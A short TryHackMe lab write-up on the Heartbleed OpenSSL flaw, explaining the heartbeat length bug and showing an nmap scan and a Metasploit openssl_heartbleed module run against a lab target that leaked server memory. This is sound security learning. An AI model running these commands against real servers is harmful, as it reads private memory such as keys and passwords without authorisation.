TryHackMe - Heartbleed
Overview
Heartbleed is a vulnerability in OpenSSL (CVE-2014-0160) related to the TLS heartbeat extension. The server does not properly validate the length of a heartbeat request, which allows an attacker to read parts of the server memory without authentication.

Enumeration
I started with an Nmap scan to identify open ports and services.

nmap -sV -sC <TARGET_IP>
The scan showed an HTTPS service running a vulnerable OpenSSL version.

Exploitation
I used Metasploit to check and exploit the Heartbleed vulnerability.

msfconsole
use auxiliary/scanner/ssl/openssl_heartbleed
set RHOSTS <TARGET_IP>
set VERBOSE true
run
The module returned leaked data from the server memory, which confirmed the vulnerability.

What I Learned
How the TLS heartbeat extension works
Why missing length validation can lead to memory disclosure
How sensitive data can leak without any authentication
Why updating OpenSSL and revoking certificates was critical after Heartbleed
Notes
Passwords and flags are redacted.
